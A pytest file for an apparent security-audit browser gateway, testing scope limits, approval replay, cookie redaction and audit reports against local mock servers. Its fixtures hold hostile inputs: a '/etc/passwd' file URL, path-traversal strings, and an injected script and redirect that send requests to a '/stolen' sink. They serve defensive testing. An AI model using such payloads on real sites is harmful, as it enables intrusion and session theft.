import asyncio
import threading
from contextlib import asynccontextmanager
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

import httpx
import pytest

from app.config import Settings
from app.errors import GatewayError
from app.main import create_app
from app.target_browser import TargetBrowserManager, scoped_url, target_origin


@pytest.mark.parametrize(
    "url",
    [
        "file:///etc/passwd",
        "http://example.com",
        "https://user:password@example.com/",
        "https://example.com/#fragment",
        "https://example.com:99999/",
    ],
)
def test_target_registration_rejects_unsafe_urls(url):
    with pytest.raises(GatewayError):
        target_origin(url)


@pytest.mark.parametrize("path", ["//other.example/", "https://other.example/", "\\other"])
def test_target_path_cannot_leave_origin(path):
    with pytest.raises(GatewayError):
        scoped_url("https://target.example", path)


def test_target_path_preserves_same_origin():
    assert scoped_url("https://target.example", "/private?q=one") == (
        "https://target.example/private?q=one"
    )


class TargetHandler(BaseHTTPRequestHandler):
    def log_message(self, *_args):
        pass

    def do_GET(self):
        if self.path == "/":
            body = (
                b'<form action="/login" method="post"><input name="user">'
                b"<button>Log in</button></form>"
            )
        elif self.path == "/private":
            authenticated = "session=SECRET_COOKIE" in self.headers.get("Cookie", "")
            body = b"PRIVATE AUDIT PAGE" if authenticated else b"SIGN IN REQUIRED"
            self.send_response(200 if authenticated else 401)
            self.send_header("Content-Type", "text/plain")
            self.end_headers()
            self.wfile.write(body)
            return
        elif self.path == "/redirect":
            self.send_response(302)
            self.send_header("Location", "https://other.example/")
            self.end_headers()
            return
        else:
            body = b"missing"
        self.send_response(200)
        self.send_header("Content-Type", "text/html")
        self.end_headers()
        self.wfile.write(body)

    def do_POST(self):
        if self.path != "/login":
            self.send_error(404)
            return
        self.send_response(302)
        self.send_header("Set-Cookie", "session=SECRET_COOKIE; HttpOnly; SameSite=Lax")
        self.send_header("Location", "/private")
        self.end_headers()


@pytest.mark.browser
async def test_manual_login_authenticated_get_and_cookie_isolation(tmp_path):
    server = ThreadingHTTPServer(("127.0.0.1", 0), TargetHandler)
    threading.Thread(target=server.serve_forever, daemon=True).start()
    manager = TargetBrowserManager(tmp_path / "profiles", headless=True)
    origin = f"http://127.0.0.1:{server.server_port}"
    try:
        opened = await manager.register(origin + "/")
        session = manager.sessions[opened["session_id"]]
        await session.page.locator("input[name=user]").fill("tester")
        await session.page.get_by_role("button", name="Log in").click()
        await session.page.wait_for_url(origin + "/private")
        result = await manager.action(opened["session_id"], "get", "/private")
        assert result["status"] == 200
        assert result["body"] == "PRIVATE AUDIT PAGE"
        assert "SECRET_COOKIE" not in str(result)
        settings = Settings(_env_file=None, local_api_key="local-secret")
        app = create_app(settings, lifespan=empty_lifespan)
        app.state.target_browser = manager
        async with httpx.AsyncClient(
            transport=httpx.ASGITransport(app), base_url="http://test"
        ) as client:
            api_result = await client.post(
                "/internal/target-browser/action",
                headers={"Authorization": "Bearer local-secret"},
                json={"session_id": opened["session_id"], "operation": "get", "path": "/private"},
            )
            assert api_result.status_code == 200
            assert api_result.json()["body"] == "PRIVATE AUDIT PAGE"
            assert "SECRET_COOKIE" not in api_result.text
        page = await manager.action(opened["session_id"], "page", "/private")
        assert page["visible_text"] == "PRIVATE AUDIT PAGE"
        with pytest.raises(GatewayError):
            await manager.action(opened["session_id"], "page", "//other.example/")
        redirected = await manager.action(opened["session_id"], "get", "/redirect")
        assert redirected["status"] in {0, 302}
        assert "SECRET_COOKIE" not in str(redirected)
    finally:
        await manager.close()
        server.shutdown()
        await asyncio.to_thread(server.server_close)


@asynccontextmanager
async def empty_lifespan(_app):
    yield


async def test_target_api_requires_key_and_registered_session(tmp_path):
    settings = Settings(_env_file=None, local_api_key="local-secret")
    app = create_app(settings, lifespan=empty_lifespan)
    app.state.target_browser = TargetBrowserManager(tmp_path / "profiles", headless=True)
    async with httpx.AsyncClient(
        transport=httpx.ASGITransport(app), base_url="http://test"
    ) as client:
        assert (await client.get("/internal/target-browser/sessions")).status_code == 401
        headers = {"Authorization": "Bearer local-secret"}
        response = await client.post(
            "/internal/target-browser/action",
            headers=headers,
            json={"session_id": "0123456789abcdef", "operation": "get", "path": "/"},
        )
        assert response.status_code == 404
        assert "local-secret" not in response.text

    unkeyed = create_app(Settings(_env_file=None, local_api_key=""), lifespan=empty_lifespan)
    unkeyed.state.target_browser = TargetBrowserManager(tmp_path / "other", headless=True)
    async with httpx.AsyncClient(
        transport=httpx.ASGITransport(unkeyed), base_url="http://test"
    ) as client:
        assert (await client.get("/internal/target-browser/sessions")).status_code == 503


@pytest.mark.parametrize(
    "path",
    [
        "/allowed/../outside",
        "/allowed/%2e%2e/outside",
        "/allowed/%252e%252e/outside",
        "/allowed/%5coutside",
        "/allowed//outside",
        "/allowed/\routside",
        "/allowed/%00",
    ],
)
def test_scope_rejects_ambiguous_paths(path):
    from app.target_policy import within_scope

    with pytest.raises(GatewayError):
        within_scope(path, ("/allowed",))


def test_scope_prefix_boundary_and_normalized_origins():
    from app.target_policy import within_scope

    assert target_origin("https://EXAMPLE.com:443/path") == "https://example.com"
    assert within_scope("/allowed/private?q=1", ("/allowed",))
    assert not within_scope("/allowed-elsewhere", ("/allowed",))


class ScopeHandler(TargetHandler):
    hits = []
    sink = ""

    def do_GET(self):
        self.hits.append(("GET", self.path))
        if self.path == "/allowed/evil":
            body = (
                f"<html><body>untrusted content<script>"
                f'Promise.allSettled([fetch("/outside"),fetch("/allowed/write",'
                f'{{method:"POST",body:"unapproved"}}),fetch("{self.sink}/stolen")])'
                f'.then(()=>document.body.dataset.done="yes");'
                f"</script></body></html>"
            ).encode()
            self.send_response(200)
            self.send_header("Content-Type", "text/html")
            self.end_headers()
            self.wfile.write(body)
        elif self.path == "/allowed/redirect":
            self.send_response(302)
            self.send_header("Location", self.sink + "/stolen")
            self.end_headers()
        elif self.path == "/allowed/echo-cookie":
            self.send_response(200)
            self.end_headers()
            self.wfile.write(self.headers.get("Cookie", "").encode())
        elif self.path == "/allowed/large":
            self.send_response(200)
            self.end_headers()
            self.wfile.write(b"x" * (1024 * 1024 + 10000))
        elif self.path == "/allowed/rotate-cookie":
            self.send_response(200)
            self.send_header("Set-Cookie", "session=ROTATED_SECRET; Path=/; HttpOnly; SameSite=Lax")
            self.end_headers()
            self.wfile.write((self.headers.get("Cookie", "") + " session=ROTATED_SECRET").encode())
        else:
            super().do_GET()

    def do_POST(self):
        self.hits.append(("POST", self.path))
        if self.path == "/allowed/write":
            length = int(self.headers.get("Content-Length", "0"))
            self.rfile.read(length)
            self.send_response(200)
            self.end_headers()
            self.wfile.write(b"mutation accepted")
        else:
            super().do_POST()


@pytest.mark.browser
async def test_scoped_browser_blocks_hostile_egress_and_approval_replay(tmp_path):
    async def approve(_proposal):
        return True

    ScopeHandler.hits = []
    server = ThreadingHTTPServer(("127.0.0.1", 0), ScopeHandler)
    sink = ThreadingHTTPServer(("127.0.0.1", 0), ScopeHandler)
    for instance in (server, sink):
        threading.Thread(target=instance.serve_forever, daemon=True).start()
    origin = f"http://127.0.0.1:{server.server_port}"
    ScopeHandler.sink = f"http://127.0.0.1:{sink.server_port}"
    manager = TargetBrowserManager(tmp_path / "profiles", headless=True, reviewer=approve)
    try:
        opened = await manager.register(
            origin, ("/allowed", "/private"), ("/allowed/write",), ("POST",)
        )
        sid = opened["session_id"]
        page = manager.sessions[sid].page
        await page.locator("input[name=user]").fill("tester")
        await page.get_by_role("button", name="Log in").click()
        await page.wait_for_url(origin + "/private")
        compared = await manager.action(sid, "compare", "/private")
        assert compared["anonymous"]["status"] == 401
        assert compared["authenticated"]["status"] == 200
        assert compared["different"]
        ScopeHandler.hits.clear()
        await manager.action(sid, "page", "/allowed/evil")
        assert page is manager.sessions[sid].page and page.url == origin + "/private"
        page = manager.sessions[sid].research_page
        await page.wait_for_function('document.body.dataset.done === "yes"')
        assert ("GET", "/outside") not in ScopeHandler.hits
        assert ("GET", "/stolen") not in ScopeHandler.hits
        assert ("POST", "/allowed/write") not in ScopeHandler.hits
        redirected = await manager.action(sid, "get", "/allowed/redirect")
        assert redirected["status"] == 302
        assert ("GET", "/stolen") not in ScopeHandler.hits
        fallback = await manager.action(sid, "page", "/allowed/redirect")
        assert fallback["status"] == 302 and fallback["page_available"] is False
        assert fallback["fallback"] == "captured_navigation_response"
        assert ("GET", "/stolen") not in ScopeHandler.hits
        with pytest.raises(GatewayError):
            await manager.action(sid, "get", "/outside")
        with pytest.raises(GatewayError):
            await manager.action(sid, "request", "/allowed/write", "POST", "{}")
        proposed = await manager.propose(sid, "/allowed/write", "POST", "{}")
        await asyncio.gather(*manager.tasks)
        approval = proposed["approval_id"]
        assert (await manager.action(sid, "approval", approval_id=approval))["state"] == "approved"
        with pytest.raises(GatewayError):
            await manager.action(
                sid, "request", "/allowed/write", "POST", '{"different":1}', approval
            )
        with pytest.raises(GatewayError):
            await manager.action(
                sid, "request", "/allowed/write", "POST", "{}", approval, identity="anonymous"
            )
        results = await asyncio.gather(
            *[
                manager.action(sid, "request", "/allowed/write", "POST", "{}", approval)
                for _ in range(2)
            ],
            return_exceptions=True,
        )
        assert sum(isinstance(result, GatewayError) for result in results) == 1, [
            str(r) for r in results
        ]
        assert ScopeHandler.hits.count(("POST", "/allowed/write")) == 1
        echoed = await manager.action(sid, "get", "/allowed/echo-cookie")
        archived = manager.audit.evidence(sid, echoed["evidence_id"])
        assert "SECRET_COOKIE" not in str(echoed) + str(archived)
        assert echoed["redacted"]
        other = await manager.register(ScopeHandler.sink)
        other_result = await manager.action(other["session_id"], "get", "/private")
        assert other_result["status"] == 401
        with pytest.raises(GatewayError):
            manager.audit.evidence(other["session_id"], echoed["evidence_id"])
        rechecked = await manager.recheck(sid, echoed["evidence_id"])
        assert (
            manager.audit.evidence(sid, rechecked["evidence_id"])["recheck_of"]
            == echoed["evidence_id"]
        )
        large = await manager.action(sid, "get", "/allowed/large")
        assert large["truncated"] and large["preview_truncated"]
        assert (
            len(manager.audit.evidence(sid, large["evidence_id"])["response"]["body"])
            == 1024 * 1024
        )
        rotated = await manager.action(sid, "get", "/allowed/rotate-cookie")
        assert "SECRET_COOKIE" not in str(rotated) and "ROTATED_SECRET" not in str(rotated)
        cookies = await manager.sessions[sid].research_context.cookies()
        assert any(c["name"] == "session" and c["value"] == "ROTATED_SECRET" for c in cookies)
        human_cookies = await manager.sessions[sid].context.cookies()
        assert not any(c["value"] == "ROTATED_SECRET" for c in human_cookies)
        assert not rotated["cookie_sync_failed"]
        await manager.close_target(other["session_id"])
        assert other["session_id"] not in manager.sessions
    finally:
        await manager.close()
        for instance in (server, sink):
            instance.shutdown()
            await asyncio.to_thread(instance.server_close)


@pytest.mark.browser
async def test_target_audit_api_end_to_end_with_changes(tmp_path):
    server = ThreadingHTTPServer(("127.0.0.1", 0), TargetHandler)
    threading.Thread(target=server.serve_forever, daemon=True).start()
    origin = f"http://127.0.0.1:{server.server_port}"
    browser = TargetBrowserManager(tmp_path / "profiles", headless=True)
    app = create_app(
        Settings(_env_file=None, local_api_key="local-secret"), lifespan=empty_lifespan
    )
    app.state.target_browser = browser
    try:
        async with httpx.AsyncClient(
            transport=httpx.ASGITransport(app),
            base_url="http://test",
            headers={"Authorization": "Bearer local-secret"},
        ) as client:
            opened = await client.post(
                "/internal/target-browser/register",
                json={"url": origin, "read_paths": ["/private"]},
            )
            assert opened.status_code == 200
            sid = opened.json()["session_id"]
            page = browser.sessions[sid].page
            await page.locator("input[name=user]").fill("tester")
            await page.get_by_role("button", name="Log in").click()
            await page.wait_for_url(origin + "/private")

            async def audit(operation, **fields):
                response = await client.post(
                    "/internal/target-browser/audit",
                    json={"session_id": sid, "operation": operation, **fields},
                )
                assert response.status_code == 200, response.text
                return response.json()

            manifest = {
                "sources": {"auth.py": "a" * 64},
                "checks": [{"id": "auth", "files": ["auth.py"], "routes": ["/private"]}],
            }
            await audit("snapshot", record=manifest)
            compared = await client.post(
                "/internal/target-browser/action",
                json={"session_id": sid, "operation": "compare", "path": "/private"},
            )
            assert compared.status_code == 200
            result = compared.json()
            original = result["authenticated"]["evidence_id"]
            baseline = (await audit("snapshot", record=manifest))["snapshot_id"]
            rechecked = await client.post(
                "/internal/target-browser/action",
                json={"session_id": sid, "operation": "recheck", "evidence_id": original},
            )
            assert rechecked.status_code == 200
            fresh = rechecked.json()["evidence_id"]
            await audit(
                "coverage",
                id="auth",
                revision=0,
                record={"status": "reviewed", "snapshot_id": baseline, "evidence_ids": [fresh]},
            )
            await audit(
                "finding",
                id="F1",
                revision=0,
                record={
                    "status": "verified",
                    "claim": "Synthetic authenticated access works",
                    "evidence_ids": [original, fresh],
                    "counterevidence_ids": [result["anonymous"]["evidence_id"]],
                    "counterevidence": "Anonymous control returned 401",
                    "poc": "Manually log in and GET /private",
                    "impact": "Synthetic access only",
                    "oracle": {"status": 200, "contains": "PRIVATE AUDIT PAGE"},
                    "snapshot_id": baseline,
                },
            )
            assert (await audit("report"))["complete"]
            archived = await audit("evidence", id=fresh)
            assert "SECRET_COOKIE" not in str(archived)
            assert '"origin":' in archived["text"] and archived["next_offset"] is None
            manifest["sources"]["auth.py"] = "b" * 64
            await audit("snapshot", record=manifest)
            report = await audit("report")
            assert not report["complete"] and report["coverage_gaps"] == ["auth"]
            assert report["findings"][0]["stale"]
            outside = await client.post(
                "/internal/target-browser/action",
                json={"session_id": sid, "operation": "get", "path": "/outside"},
            )
            assert outside.status_code == 403
            closed = await client.post("/internal/target-browser/close", json={"session_id": sid})
            assert closed.status_code == 200 and closed.json()["closed"]
    finally:
        await browser.close()
        server.shutdown()
        await asyncio.to_thread(server.server_close)


async def test_denied_expired_approval_and_consequential_get_fail_before_network(tmp_path):
    from time import monotonic
    from types import SimpleNamespace

    from app.target_browser import TargetSession

    async def deny(_proposal):
        return False

    async def close():
        pass

    manager = TargetBrowserManager(tmp_path / "profiles", reviewer=deny)
    sid = "a" * 16
    session = TargetSession(
        "https://target.example",
        SimpleNamespace(close=close),
        SimpleNamespace(is_closed=lambda: False),
        asyncio.Lock(),
        ("/allowed",),
        ("/allowed/write",),
        ("POST",),
    )
    manager.sessions[sid] = session
    try:
        proposal = await manager.propose(sid, "/allowed/write", "POST", "{}")
        await asyncio.gather(*manager.tasks)
        approval = proposal["approval_id"]
        assert (await manager.action(sid, "approval", approval_id=approval))["state"] == "denied"
        with pytest.raises(GatewayError, match="fresh desktop approval"):
            await manager.action(sid, "request", "/allowed/write", "POST", "{}", approval)
        session.proposals[approval]["state"] = "approved"
        session.proposals[approval]["expires"] = monotonic() - 1
        assert (await manager.action(sid, "approval", approval_id=approval))["state"] == "expired"
        with pytest.raises(GatewayError):
            await manager.action(sid, "request", "/allowed/write", "POST", "{}", approval)
        with pytest.raises(GatewayError):
            await manager.action(sid, "get", "/allowed/delete")
        with pytest.raises(GatewayError):
            await manager.propose(sid, "/outside", "POST", "{}")
    finally:
        await manager.close()
